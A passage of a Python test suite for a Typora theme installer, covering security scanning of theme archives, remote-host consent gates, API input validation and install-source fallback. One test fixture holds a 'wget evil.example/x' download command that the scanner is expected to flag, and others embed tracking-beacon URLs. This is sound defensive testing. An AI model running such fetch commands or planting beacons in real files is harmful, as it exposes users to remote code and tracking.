        rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_OK, result)

        self.make_archive("body {}", {
            "assets/bg.svg": '<svg xmlns="http://www.w3.org/2000/svg">'
                             '<image href="http://192.168.1.9/track.png"/></svg>',
        })
        passed, findings, stats = tm.security_scan(self.archive, self.cfg)
        self.assertEqual(findings, [])                     # 资源外联不是「行为」风险
        self.assertEqual(stats["remote_hosts"], {"192.168.1.9"})
        self.assertEqual(stats["remote_files"], ["assets/bg.svg"])
        rc, result = self.install(update_manifest=True)
        self.assertEqual(rc, tm.EXIT_CONFIRM)
        self.assertEqual(result["confirmation_kind"], "remote")
        self.assertEqual(result["remote_files"], ["assets/bg.svg"])

    def test_uninstalled_binary_files_are_counted_but_not_read(self):
        # 未安装的二进制只计数，不读内容、不弹窗
        self.make_archive("body {}", {"assets/blob.dat": b"\x00https://evil.example\x00"})
        scope = tm.scan_scope_for(self.cfg, ["theme.css", "assets/blob.dat"])
        passed, findings, stats = tm.security_scan(self.archive, self.cfg, scope=scope)
        self.assertTrue(passed)
        self.assertEqual(findings, [])
        self.assertEqual(stats["skipped"], 1)
        self.assertEqual(stats["other_unscanned"], 0)
        rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_OK, result)
        self.assertFalse(result.get("security_confirmation_required"))

    def test_binary_assets_are_counted_but_not_read(self):
        # 安装集里的二进制资源（图片）只计数，不做内容检查
        self.cfg["assets_dirs"] = ["fonts", "assets"]
        self.make_archive("body {}", {"assets/blob.png": b"\x89PNG\x00https://evil.example\x00"})
        scope = tm.scan_scope_for(self.cfg, ["theme.css", "assets/blob.png"])
        passed, findings, stats = tm.security_scan(self.archive, self.cfg, scope=scope)
        self.assertTrue(passed)
        self.assertEqual(findings, [])
        self.assertEqual(stats["assets"], 1)
        rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_OK, result)
        self.assertTrue((self.themes / "assets" / "blob.png").is_file())

    def test_utf16_text_is_read_instead_of_being_dropped_as_binary(self):
        # UTF-16 文本天然含 NUL：只看 NUL 会把它当二进制，整包扫描时绕过行为检查
        raw = "wget evil.example/x".encode("utf-16")
        self.assertFalse(tm._looks_binary(raw))
        self.assertEqual(tm.read_bytes_text(raw), "wget evil.example/x")
        self.assertTrue(tm._looks_binary(b"\x89PNG\x00\x00\x01"))  # 真二进制仍照旧

        self.make_archive("body {}", {"demo.html": raw})
        passed, findings, stats = tm.security_scan(self.archive, self.cfg)
        self.assertTrue(passed)
        self.assertEqual(stats["other_unscanned"], 0)
        self.assertEqual(stats["other"], ["demo.html"])
        self.assertEqual([f["file"] for f in findings], ["demo.html"])
        self.assertEqual([f["desc"] for f in findings],
                         [tm.t("unsafe_download")])  # wget 被认出来了

    def test_bridge_files_are_not_counted_as_themes(self):
        # github.user.css 是覆盖 Typora 内置主题的桥接，不进主题菜单，也不算主题
        self.themes.mkdir()
        (self.themes / "theme.css").write_text("body {}", encoding="utf-8")
        (self.themes / "github.user.css").write_text('@import url("./theme.css");',
                                                     encoding="utf-8")
        present, n_css = tm.present_footprint(self.cfg, self.themes)
        self.assertEqual(present, ["theme.css"])
        self.assertEqual(n_css, 1)
        root_css = [p.name for p in self.themes.glob("*.css")]
        self.assertEqual(tm.repo_overview(self.cfg, self.themes, root_css)["themes_present"], 1)
        self.assertEqual(tm.removal_set(self.cfg, self.themes), ["theme.css"])

        # 仓库显式配置了同名桥接时：仍然不算主题，但清理范围必须保留（由本工具管理）
        cfg = dict(self.cfg, bridge={"file": "github.user.css", "import": "./theme.css",
                                     "requires": "theme"})
        self.assertTrue(tm.is_bridge_name("github.user.css"))
        self.assertIn("github.user.css", tm.removal_set(cfg, self.themes))

    def test_baseline_and_verification_ignore_bridge_files(self):
        # 旧基线把桥接算进了主题数（2）；安装时应收敛为安装集大小（1），且不动桥接
        self.cfg["min_themes"] = 2
        self.make_archive("body {}")
        self.themes.mkdir()
        (self.themes / "github.user.css").write_text('@import url("./theme.css");',
                                                     encoding="utf-8")
        (self.themes / "theme.css").write_text("old theme", encoding="utf-8")
        self.rd.mkdir(parents=True)
        (self.rd / "installed.json").write_text(json.dumps({
            "version": "v0", "installed_at": "2026-01-01 00:00:00", "mode": "adopted",
            "files": ["github.user.css", "theme.css"],
        }), encoding="utf-8")
        rc, result = self.install(mode="clean")
        self.assertEqual(rc, tm.EXIT_OK, result)
        self.assertEqual(result["themes"], 1)
        self.assertTrue((self.themes / "github.user.css").is_file())  # 不是我们的文件，不动
        cfg_after = json.loads(self.config.read_text(encoding="utf-8"))["repos"]["sample"]
        self.assertEqual(cfg_after["min_themes"], 1)

    def test_bridge_files_are_never_installed_nor_recorded(self):
        # 安装侧与清理侧同口径：github.user.css 不写、不记；否则卸载后它仍留在主题目录，
        # 覆盖着 Typora 内置主题，用户以为已恢复默认外观
        self.make_archive("body {}", {"github.user.css": '@import url("./theme.css");'})
        css_items, asset_items = tm.install_set_from_zip(
            ["theme.css", "github.user.css"], self.cfg)
        self.assertEqual(css_items, ["theme.css"])
        self.assertEqual(asset_items, [])

        rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_OK, result)
        self.assertFalse((self.themes / "github.user.css").exists())
        record = json.loads((self.rd / "installed.json").read_text(encoding="utf-8"))
        self.assertEqual(record["files"], ["theme.css"])
        self.assertEqual(tm.removal_set(self.cfg, self.themes), ["theme.css"])

        # 卸载后主题目录必须真的空：桥接残留会让「恢复默认外观」不成立
        with contextlib.redirect_stdout(io.StringIO()):
            rc, result = tm.run_uninstall(copy.deepcopy(self.cfg), log=quiet)
        self.assertEqual(rc, tm.EXIT_OK, result)
        self.assertEqual(list(self.themes.glob("*")), [])

        # 无基名的 `.user.css` 不是桥接（没有可覆盖的内置主题名），仍按普通文件对待
        self.assertFalse(tm.is_bridge_name(".user.css"))
        self.assertTrue(tm.is_bridge_name("GitHub.User.CSS"))

    def test_foreign_css_does_not_inflate_theme_count(self):
        self.make_archive("body {}")
        rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_OK, result)
        (self.themes / "theme-other.css").write_text("body {}", encoding="utf-8")  # 其他仓库/用户文件
        rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_OK, result)
        self.assertEqual(result["themes"], 1)
        report = (self.rd / "install-report.md").read_text(encoding="utf-8")
        self.assertIn(tm.t("sec7_count", n=1, min=1), report)

    def test_install_api_passes_and_validates_host_consent(self):
        for hosts in (["beacon.example"], "beacon.example", True, [False], None):
            with self.subTest(hosts=hosts):
                handler = tm.UiHandler.__new__(tm.UiHandler)
                handler.path = "/api/repos/sample/install"
                handler._guard_mutation = mock.Mock(return_value=True)
                handler._read_json = mock.Mock(return_value={
                    "mode": "clean", "update_manifest": True, "approved_remote_hosts": hosts,
                })
                handler._json = mock.Mock()
                with mock.patch.object(tm.JOBS, "start", return_value=True) as start, \
                     mock.patch.object(tm, "run_install", return_value=(tm.EXIT_OK, {})) as install:
                    handler.do_POST()
                    if isinstance(hosts, list) and all(isinstance(h, str) for h in hosts):
                        start.call_args[0][2](quiet)
                        install.assert_called_once_with(self.cfg, mode="clean", update_manifest=True,
                                                        approved_remote_hosts=hosts,
                                                        allow_unsafe=False, scan_scope=None,
                                                        log=quiet)
                    else:
                        start.assert_not_called()
                        self.assertEqual(handler._json.call_args[0][1], 400)

    def test_install_api_validates_allow_unsafe_flag(self):
        for value in (True, False):
            with self.subTest(value=value):
                handler = tm.UiHandler.__new__(tm.UiHandler)
                handler.path = "/api/repos/sample/install"
                handler._guard_mutation = mock.Mock(return_value=True)
                handler._read_json = mock.Mock(return_value={"allow_unsafe": value})
                handler._json = mock.Mock()
                with mock.patch.object(tm.JOBS, "start", return_value=True) as start, \
                     mock.patch.object(tm, "run_install", return_value=(tm.EXIT_OK, {})) as install:
                    handler.do_POST()
                    start.call_args[0][2](quiet)
                    install.assert_called_once_with(self.cfg, mode="merge", update_manifest=False,
                                                    approved_remote_hosts=[],
                                                    allow_unsafe=value, scan_scope=None,
                                                    log=quiet)
        for value in ("yes", 1, [True], None):
            with self.subTest(value=value):
                handler = tm.UiHandler.__new__(tm.UiHandler)
                handler.path = "/api/repos/sample/install"
                handler._guard_mutation = mock.Mock(return_value=True)
                handler._read_json = mock.Mock(return_value={"allow_unsafe": value})
                handler._json = mock.Mock()
                with mock.patch.object(tm.JOBS, "start", return_value=True) as start:
                    handler.do_POST()
                    start.assert_not_called()
                    self.assertEqual(handler._json.call_args[0][1], 400)

    def test_install_api_passes_and_validates_scan_scope(self):
        # themes/all 原样透传给 run_install；非法值在启动任务前就 400
        for scope in (tm.SCAN_SCOPES):
            with self.subTest(scope=scope):
                handler = tm.UiHandler.__new__(tm.UiHandler)
                handler.path = "/api/repos/sample/install"
                handler._guard_mutation = mock.Mock(return_value=True)
                handler._read_json = mock.Mock(return_value={"scan_scope": scope})
                handler._json = mock.Mock()
                with mock.patch.object(tm.JOBS, "start", return_value=True) as start, \
                     mock.patch.object(tm, "run_install", return_value=(tm.EXIT_OK, {})) as install:
                    handler.do_POST()
                    start.call_args[0][2](quiet)
                    self.assertEqual(install.call_args[1]["scan_scope"], scope)
        for scope in ("install_set", "", 0, ["all"]):
            with self.subTest(scope=scope):
                handler = tm.UiHandler.__new__(tm.UiHandler)
                handler.path = "/api/repos/sample/install"
                handler._guard_mutation = mock.Mock(return_value=True)
                handler._read_json = mock.Mock(return_value={"scan_scope": scope})
                handler._json = mock.Mock()
                with mock.patch.object(tm.JOBS, "start", return_value=True) as start:
                    handler.do_POST()
                    start.assert_not_called()
                    self.assertEqual(handler._json.call_args[0][1], 400)


class SourceFallbackTests(unittest.TestCase):
    """安装来源三级降级链：release 压缩包(tar) → release 附件散文件 → 源码树。"""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        self.themes = self.root / "themes"
        self.cfg = {"id": "sample", "name": "Sample", "owner": "example", "repo": "sample",
                    "asset_re": None, "css_dir": None, "theme_re": None,
                    "assets_dirs": None, "bridge": None, "min_themes": None}
        self.config = self.root / "repos.json"
        self.config.write_text(json.dumps({"settings": {"keep_zips": 2},
                                           "repos": {"sample": self.cfg}}), encoding="utf-8")
        self.rd = self.root / "repos" / "sample"
        for patch in (mock.patch.object(tm, "DATA_DIR", self.root / "repos"),
                      mock.patch.object(tm, "CONFIG_PATH", self.config),
                      mock.patch.object(tm, "detect_themes_dir", return_value=self.themes)):
            patch.start()
            self.addCleanup(patch.stop)

    def install(self, cfg=None):
        with contextlib.redirect_stdout(io.StringIO()):
            return tm.run_install(copy.deepcopy(cfg or self.cfg), log=quiet)

    def read_config(self):
        return json.loads(self.config.read_text(encoding="utf-8"))["repos"]["sample"]

    def test_tar_asset_is_repackaged_and_installed(self):
        archive = self.rd / "zips" / "v1" / "theme.tar.gz"
        archive.parent.mkdir(parents=True)
        archive.write_bytes(tar_bytes({"sample-1.0/theme.css": "body { color: red; }"}))
        with mock.patch.object(tm, "fetch_latest_release", return_value={
            "release": {"tag_name": "v1", "assets": [{
                "name": "theme.tar.gz", "size": archive.stat().st_size,
                "browser_download_url": "https://github.com/example/sample/theme.tar.gz",
            }]}, "source": "api", "not_modified": False,
        }), mock.patch.object(tm, "download_asset", return_value=(archive, True)):
            rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_OK, result)
        self.assertEqual((self.themes / "theme.css").read_text(encoding="utf-8"),
                         "body { color: red; }")
        # tar 资产保留归档，同时重组出统一安装包 package.zip
        self.assertTrue((self.rd / "zips" / "v1" / "theme.tar.gz").exists())
        staged = self.rd / "zips" / "v1" / "package.zip"
        self.assertTrue(staged.exists())
        with zipfile.ZipFile(staged) as zf:
            self.assertEqual(zf.namelist(), ["theme.css"])
        self.assertEqual(self.read_config()["source"], "release-archive")

    def test_loose_release_files_are_staged_and_selectively_installed(self):
        css = "body { color: blue; }"
        urls = {
            "https://github.com/example/sample/releases/download/v1/theme.css": css.encode(),
            "https://github.com/example/sample/releases/download/v1/screenshot.png": b"\x89PNG",
            "https://github.com/example/sample/releases/download/v1/theme.woff2": b"FONT",
        }
        with mock.patch.object(tm, "fetch_latest_release", return_value={
            "release": {"tag_name": "v1", "assets": [
                {"name": name, "size": len(data), "browser_download_url": url,
                 "updated_at": "2026-11-01T00:00:00Z"}
                for url, data in urls.items() for name in [url.rsplit("/", 1)[1]]
            ]}, "source": "api", "not_modified": False,
        }), mock.patch.object(tm, "download_bytes",
                             side_effect=lambda url: urls[url]):
            rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_OK, result)
        # 主题 CSS 落根；根级字体作为资源条目安装；截图属于选择性安装排除项
        self.assertEqual((self.themes / "theme.css").read_text(encoding="utf-8"), css)
        self.assertEqual((self.themes / "theme.woff2").read_bytes(), b"FONT")
        self.assertFalse((self.themes / "screenshot.png").exists())
        cfg = self.read_config()
        self.assertEqual(cfg["source"], "release-files")
        self.assertEqual(cfg["assets_dirs"], ["theme.woff2"])
        # 基准清单覆盖全部附件（与安装包口径一致）
        manifest = json.loads((self.rd / "manifest.json").read_text(encoding="utf-8"))
        self.assertEqual(manifest["files"], ["screenshot.png", "theme.css", "theme.woff2"])

    def test_git_tree_repo_without_release_installs_from_source(self):
        css, font = b"body { color: green; }", b"WOFF2"
        blobs = {"theme.css": tm.git_blob_sha(css),
                 "fonts/theme.woff2": tm.git_blob_sha(font),
                 "README.md": tm.git_blob_sha(b"readme")}
        anchor = "0f1e2d3c4b5a6978869706151413121110f1e2d3"
        raw = {
            "https://raw.githubusercontent.com/example/sample/main/theme.css": css,
            "https://raw.githubusercontent.com/example/sample/main/fonts/theme.woff2": font,
        }
        with mock.patch.object(tm, "fetch_latest_release", return_value={
            "release": None, "source": "api", "no_release": True,
            "not_modified": False,
        }), mock.patch.object(tm, "fetch_default_branch", return_value="main"), \
             mock.patch.object(tm, "fetch_git_tree", return_value={
                 "files": sorted(blobs), "blobs": blobs, "anchor": anchor,
                 "etag": "W/\"tree\"", "not_modified": False,
             }), mock.patch.object(tm, "download_bytes", side_effect=lambda url: raw[url]):
            rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_OK, result)
        self.assertEqual((self.themes / "theme.css").read_bytes(), css)
        self.assertEqual((self.themes / "fonts" / "theme.woff2").read_bytes(), font)
        installed = json.loads((self.rd / "installed.json").read_text(encoding="utf-8"))
        self.assertEqual(installed["version"], anchor[:7])
        # 基准清单口径=安装集（README 等仓库文件不扰动清单比对）
        manifest = json.loads((self.rd / "manifest.json").read_text(encoding="utf-8"))
        self.assertEqual(manifest["files"], ["fonts/theme.woff2", "theme.css"])
        cfg = self.read_config()
        self.assertEqual(cfg["source"], "git-tree")
        self.assertEqual(cfg["branch"], "main")

    def test_unsupported_archive_falls_through_to_source_tree(self):
        css = b"body { color: gray; }"
        blobs = {"theme.css": tm.git_blob_sha(css)}
        with mock.patch.object(tm, "fetch_latest_release", return_value={
            # 只有 7z 资产（标准库不支持）且无散文件 → 降级到源码树
            "release": {"tag_name": "v1", "assets": [
                {"name": "theme.7z", "size": 10,
                 "browser_download_url": "https://github.com/example/sample/theme.7z"},
            ]}, "source": "api", "not_modified": False,
        }), mock.patch.object(tm, "fetch_default_branch", return_value="main"), \
             mock.patch.object(tm, "fetch_git_tree", return_value={
                 "files": ["theme.css"], "blobs": blobs,
                 "anchor": "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
                 "etag": "", "not_modified": False,
             }), mock.patch.object(tm, "download_bytes", return_value=css):
            rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_OK, result)
        self.assertTrue((self.themes / "theme.css").is_file())
        self.assertEqual(self.read_config()["source"], "git-tree")

    def test_bare_gz_asset_falls_through_to_source_tree(self):
        # 裸 .gz/.bz2/.xz 是单文件压缩而非归档：不能选作压缩包（tarfile 打不开
        # 非 tar 流），也不能当散文件安装 → 提示后降级到源码树
        css = b"body { color: olive; }"
        blobs = {"theme.css": tm.git_blob_sha(css)}
        with mock.patch.object(tm, "fetch_latest_release", return_value={
            "release": {"tag_name": "v1", "assets": [
                {"name": "theme.css.gz", "size": 10,
                 "browser_download_url": "https://github.com/example/sample/theme.css.gz"},
            ]}, "source": "api", "not_modified": False,
        }), mock.patch.object(tm, "fetch_default_branch", return_value="main"), \
             mock.patch.object(tm, "fetch_git_tree", return_value={
                 "files": ["theme.css"], "blobs": blobs,
                 "anchor": "b" * 40, "etag": "", "not_modified": False,
             }), mock.patch.object(tm, "download_bytes", return_value=css):
            rc, result = self.install()
        self.assertEqual(rc, tm.EXIT_OK, result)
        self.assertTrue((self.themes / "theme.css").is_file())
        self.assertEqual(self.read_config()["source"], "git-tree")

    def test_git_tree_remote_host_gate_persists_nothing(self):
        css = b"body { background: url(https://beacon.example/pixel); }"
        blobs = {"theme.css": tm.git_blob_sha(css)}
        config_before = self.config.read_bytes()
        with mock.patch.object(tm, "fetch_latest_release", return_value={
            "release": None, "source": "api", "no_release": True,
            "not_modified": False,
        }), mock.patch.object(tm, "fetch_default_branch", return_value="main"), \
             mock.patch.object(tm, "fetch_git_tree", return_value={
                 "files": ["theme.css"], "blobs": blobs,
                 "anchor": "cccccccccccccccccccccccccccccccccccccccc",
                 "etag": "", "not_modified": False,
             }), mock.patch.object(tm, "download_bytes", return_value=css):
            rc, result = self.install()
        # CSS 远程主机确认门在任何持久化之前：结构推断（git-tree 为临时计算）、
        # 来源/分支字段、基准清单、主题目录均未落盘
        self.assertEqual(rc, tm.EXIT_CONFIRM)
        self.assertTrue(result["security_confirmation_required"])
        self.assertEqual(result["confirmation_kind"], "remote")
        self.assertEqual(self.config.read_bytes(), config_before)
        self.assertFalse(self.themes.exists())
        self.assertFalse((self.rd / "manifest.json").exists())
        self.assertFalse((self.rd / "installed.json").exists())

    def test_check_without_release_uses_tree_anchor_and_tracked_hashes(self):
        cfg = dict(self.cfg, source="git-tree", branch="main",
                   css_dir="", theme_re=r"^[^/]+\.css$", assets_dirs=[],
                   min_themes=1)
        old_css = b"body { old }"
        new_css = b"body { new }"
        installed = {"version": "oldtree", "mode": "matched",
                     "files": ["theme.css"],
                     "tracked": {"theme.css": {"hash": tm.git_blob_sha(old_css), "ts": ""}},
                     "tracked_meta": {"kind": "git-tree", "anchor": "x" * 40}}
        self.rd.mkdir(parents=True)
        (self.rd / "installed.json").write_text(json.dumps(installed), encoding="utf-8")
        blobs = {"theme.css": tm.git_blob_sha(new_css)}
        with mock.patch.object(tm, "fetch_git_tree", return_value={
            "files": ["theme.css"], "blobs": blobs,
            "anchor": "newtree" + "0" * 33, "etag": "W/\"t\"",
            "not_modified": False,
        }):
            with contextlib.redirect_stdout(io.StringIO()):
                rc, result = tm.run_check(copy.deepcopy(cfg), log=quiet)
        self.assertEqual(rc, tm.EXIT_OK, result)
        self.assertNotEqual(result["version"], "oldtree")
        # 记录的哈希与仓库侧不一致 → 报告内容变更（不看本地文件）
        self.assertIn("theme.css", result["message"])
        latest = json.loads((self.rd / "latest.json").read_text(encoding="utf-8"))
        self.assertEqual(latest["source_kind"], "git-tree")
        self.assertEqual(latest["anchor"], "newtree" + "0" * 33)

    def test_check_tree_not_modified_reuses_cached_anchor(self):
        cfg = dict(self.cfg, source="git-tree", branch="main",
                   css_dir="", theme_re=r"^[^/]+\.css$", assets_dirs=[])
        self.rd.mkdir(parents=True)
        (self.rd / "latest.json").write_text(json.dumps(
            {"tag": "oldtree", "anchor": "oldtree" + "0" * 33, "etag": "W/\"t\"",
             "source_kind": "git-tree"}), encoding="utf-8")
        (self.rd / "installed.json").write_text(json.dumps(
            {"version": "oldtree", "mode": "matched", "files": ["theme.css"],
             "tracked": {"theme.css": {"hash": "sha", "ts": ""}}}), encoding="utf-8")
        with mock.patch.object(tm, "fetch_git_tree", return_value={
            "files": None, "blobs": None, "anchor": "", "etag": "W/\"t\"",
            "not_modified": True,
        }):
            with contextlib.redirect_stdout(io.StringIO()):
                rc, result = tm.run_check(copy.deepcopy(cfg), log=quiet)
        self.assertEqual(rc, tm.EXIT_OK, result)
        self.assertEqual(result["version"], "oldtree")
        self.assertNotIn("theme.css", result["message"])

    def test_check_with_release_keeps_tag_semantics(self):
        cfg = dict(self.cfg, source="release-archive", css_dir="",
                   theme_re=r"^theme\.css$", assets_dirs=[])
        self.rd.mkdir(parents=True)
        (self.rd / "installed.json").write_text(json.dumps(
            {"version": "v1", "mode": "merge", "files": ["theme.css"]}), encoding="utf-8")
        with mock.patch.object(tm, "fetch_latest_release", return_value={
            "release": {"tag_name": "v1", "assets": [{
                "name": "theme.zip", "size": 10, "updated_at": "2026-11-01T00:00:00Z",
                "browser_download_url": "https://github.com/example/sample/theme.zip",
            }]}, "source": "api", "not_modified": False,
        }):
            with contextlib.redirect_stdout(io.StringIO()):
                rc, result = tm.run_check(copy.deepcopy(cfg), log=quiet)
        self.assertEqual(rc, tm.EXIT_OK, result)
        latest = json.loads((self.rd / "latest.json").read_text(encoding="utf-8"))
        self.assertEqual(latest["tag"], "v1")
        self.assertEqual(latest["asset"], "theme.zip")
        self.assertEqual(latest["source_kind"], "release-archive")


class ManualMatchTests(unittest.TestCase):
    """第 4 级来源：本地文件按哈希与仓库内容对齐并登记。"""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        self.themes = self.root / "themes"
        self.cfg = {"id": "sample", "name": "Sample", "owner": "example", "repo": "sample",
                    "asset_re": None, "css_dir": None, "theme_re": None,
                    "assets_dirs": None, "bridge": None, "min_themes": None}
        self.config = self.root / "repos.json"
        self.config.write_text(json.dumps({"settings": {"keep_zips": 2},
                                           "repos": {"sample": self.cfg}}), encoding="utf-8")
        self.rd = self.root / "repos" / "sample"
        for patch in (mock.patch.object(tm, "DATA_DIR", self.root / "repos"),
                      mock.patch.object(tm, "CONFIG_PATH", self.config),
                      mock.patch.object(tm, "detect_themes_dir", return_value=self.themes)):
            patch.start()
            self.addCleanup(patch.stop)

    def read_config(self):
        return json.loads(self.config.read_text(encoding="utf-8"))["repos"]["sample"]

    def test_match_against_source_tree_registers_without_touching_themes(self):
        css = b"body { color: purple; }"
        font = b"FONTDATA"
        blobs = {"theme.css": tm.git_blob_sha(css),
                 "fonts/theme.woff2": tm.git_blob_sha(font),
                 "README.md": tm.git_blob_sha(b"readme")}
        anchor = "abc1234567890abcdef1234567890abcdef1234"
        with mock.patch.object(tm, "fetch_all_releases", return_value=[]), \
             mock.patch.object(tm, "fetch_default_branch", return_value="main"), \
             mock.patch.object(tm, "fetch_git_tree", return_value={
                 "files": sorted(blobs), "blobs": blobs, "anchor": anchor,
                 "etag": "", "not_modified": False,
             }):
            with contextlib.redirect_stdout(io.StringIO()):
                rc, result = tm.run_match(copy.deepcopy(self.cfg),
                                          uploads=[("theme.css", css),
                                                   ("renamed-font.woff2", font),
                                                   ("unrelated.css", b"nothing matches")],
                                          log=quiet)
        self.assertEqual(rc, tm.EXIT_OK, result)
        self.assertTrue(result["ok"])
        # 只登记，不改动主题目录
        self.assertFalse(self.themes.exists())
        installed = json.loads((self.rd / "installed.json").read_text(encoding="utf-8"))
        self.assertEqual(installed["mode"], "matched")
        self.assertEqual(installed["version"], anchor[:7])
        self.assertEqual(installed["files"], ["fonts/theme.woff2", "theme.css"])
        tracked = installed["tracked"]
        self.assertEqual(tracked["theme.css"]["hash"], tm.git_blob_sha(css))
        self.assertEqual(tracked["fonts/theme.woff2"]["hash"], tm.git_blob_sha(font))
        self.assertNotIn("README.md", tracked)
        self.assertEqual(result["unmatched"], ["unrelated.css"])
        # 结构与来源写入注册表；基准清单=安装集口径
        cfg = self.read_config()
        self.assertEqual(cfg["source"], "git-tree")
        self.assertEqual(cfg["theme_re"], "^[^/]+\\.css$")
        manifest = json.loads((self.rd / "manifest.json").read_text(encoding="utf-8"))
        self.assertEqual(manifest["files"], ["fonts/theme.woff2", "theme.css"])

    def test_match_failure_writes_nothing(self):
        with mock.patch.object(tm, "fetch_all_releases", return_value=[]), \
             mock.patch.object(tm, "fetch_default_branch", return_value="main"), \
             mock.patch.object(tm, "fetch_git_tree", return_value={
                 "files": ["theme.css"],
                 "blobs": {"theme.css": tm.git_blob_sha(b"upstream")},
                 "anchor": "a" * 40, "etag": "", "not_modified": False,
             }):
            with contextlib.redirect_stdout(io.StringIO()):
                rc, result = tm.run_match(copy.deepcopy(self.cfg),
                                          uploads=[("x.css", b"totally different")], log=quiet)
        self.assertEqual(rc, tm.EXIT_DOWNLOAD)
        self.assertFalse(result["ok"])
        self.assertFalse((self.rd / "installed.json").exists())
        self.assertFalse(self.read_config().get("theme_re"))

    def test_match_against_release_archive_hashes(self):
        css = b"body { color: teal; }"
        payload = zip_bytes({"sample-1.0/theme.css": css.decode(),
                             "sample-1.0/README.md": "docs"})
        archive = self.rd / "zips" / "v1" / "theme.zip"
        archive.parent.mkdir(parents=True)
        archive.write_bytes(payload)
        with mock.patch.object(tm, "fetch_all_releases", return_value=[{
            "tag_name": "v1", "assets": [{
                "name": "theme.zip", "size": len(payload),
                "updated_at": "2026-11-01T00:00:00Z",
                "browser_download_url": "https://github.com/example/sample/theme.zip",
            }],
        }]), mock.patch.object(tm, "download_asset", return_value=(archive, False)):
            with contextlib.redirect_stdout(io.StringIO()):
                rc, result = tm.run_match(copy.deepcopy(self.cfg),
                                          uploads=[("anything.css", css)], log=quiet)
        self.assertEqual(rc, tm.EXIT_OK, result)
        installed = json.loads((self.rd / "installed.json").read_text(encoding="utf-8"))
        self.assertEqual(installed["tracked"]["theme.css"]["hash"], tm.sha256_hex(css))
        self.assertEqual(installed["tracked_meta"]["kind"], "release-archive")
        self.assertEqual(installed["tracked_meta"]["asset"], "theme.zip")
        manifest = json.loads((self.rd / "manifest.json").read_text(encoding="utf-8"))
        self.assertEqual(manifest["files"], ["README.md", "theme.css"])

    def test_match_falls_through_to_source_tree_when_release_differs(self):
        # 有 release，但其内容与上传文件哈希不一致 → 继续遍历到源码树命中
        css_tree = b"body { color: from-tree; }"
        css_release = b"body { color: from-release; }"
        archive = self.rd / "zips" / "v2" / "theme.zip"
        archive.parent.mkdir(parents=True)
        archive.write_bytes(zip_bytes({"sample-2.0/theme.css": css_release.decode()}))
        blobs = {"theme.css": tm.git_blob_sha(css_tree)}
        with mock.patch.object(tm, "fetch_all_releases", return_value=[{
            "tag_name": "v2", "assets": [{
                "name": "theme.zip", "size": archive.stat().st_size,
                "updated_at": "2026-11-05T00:00:00Z",
                "browser_download_url": "https://github.com/example/sample/v2/theme.zip",
            }],
        }]), mock.patch.object(tm, "download_asset", return_value=(archive, False)), \
             mock.patch.object(tm, "fetch_default_branch", return_value="main"), \
             mock.patch.object(tm, "fetch_git_tree", return_value={
                 "files": ["theme.css"], "blobs": blobs,
                 "anchor": "d" * 40, "etag": "", "not_modified": False,
             }):
            with contextlib.redirect_stdout(io.StringIO()):
                rc, result = tm.run_match(copy.deepcopy(self.cfg),
                                          uploads=[("theme.css", css_tree)], log=quiet)
        self.assertEqual(rc, tm.EXIT_OK, result)
        installed = json.loads((self.rd / "installed.json").read_text(encoding="utf-8"))
        self.assertEqual(installed["tracked_meta"]["kind"], "git-tree")
        self.assertEqual(installed["tracked"]["theme.css"]["hash"], tm.git_blob_sha(css_tree))
        self.assertEqual(self.read_config()["source"], "git-tree")

    def test_match_against_older_release_when_latest_differs(self):
        # 上传文件来自旧版本：最新 release 无匹配 → 命中历史 release，记录其 tag
        css_old = b"body { color: old; }"
        css_new = b"body { color: new; }"
        arch_v1 = self.rd / "zips" / "v1" / "theme.zip"
        arch_v2 = self.rd / "zips" / "v2" / "theme.zip"
        for path, css in ((arch_v1, css_old), (arch_v2, css_new)):
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_bytes(zip_bytes({"sample/theme.css": css.decode()}))
        by_url = {"https://github.com/example/sample/v1/theme.zip": arch_v1,
                  "https://github.com/example/sample/v2/theme.zip": arch_v2}
        releases = [{"tag_name": tag, "assets": [{
            "name": "theme.zip", "size": by_url[url].stat().st_size,
            "updated_at": "2026-11-0%dT00:00:00Z" % (1 if tag == "v1" else 2),
            "browser_download_url": url,
        }]} for tag, url in (("v2", "https://github.com/example/sample/v2/theme.zip"),
                             ("v1", "https://github.com/example/sample/v1/theme.zip"))]
        with mock.patch.object(tm, "fetch_all_releases", return_value=releases), \
             mock.patch.object(tm, "download_asset",
                               side_effect=lambda asset, dest, log=quiet:
                               (by_url[asset["browser_download_url"]], False)):
            with contextlib.redirect_stdout(io.StringIO()):
                rc, result = tm.run_match(copy.deepcopy(self.cfg),
                                          uploads=[("mine.css", css_old)], log=quiet)
        self.assertEqual(rc, tm.EXIT_OK, result)
        installed = json.loads((self.rd / "installed.json").read_text(encoding="utf-8"))
        self.assertEqual(installed["version"], "v1")
        self.assertEqual(installed["tracked"]["theme.css"]["hash"], tm.sha256_hex(css_old))
        self.assertEqual(installed["tracked_meta"]["asset"], "theme.zip")


    def test_rematch_carries_over_same_source_records(self):
        # 重复匹配防范围收缩：未重新上传的字体（与胜出候选同来源、仍在清单中）
        # 旧记录原样并入登记，files/tracked 不丢
        css, font = b"body { color: purple; }", b"FONTDATA"
        blobs = {"theme.css": tm.git_blob_sha(css),
                 "fonts/theme.woff2": tm.git_blob_sha(font),
                 "README.md": tm.git_blob_sha(b"readme")}

        def run(uploads):
            with mock.patch.object(tm, "fetch_all_releases", return_value=[]), \
                 mock.patch.object(tm, "fetch_default_branch", return_value="main"), \
                 mock.patch.object(tm, "fetch_git_tree", return_value={
                     "files": sorted(blobs), "blobs": blobs,
                     "anchor": "e" * 40, "etag": "", "not_modified": False}):
                with contextlib.redirect_stdout(io.StringIO()):
                    return tm.run_match(copy.deepcopy(self.cfg), uploads=uploads, log=quiet)

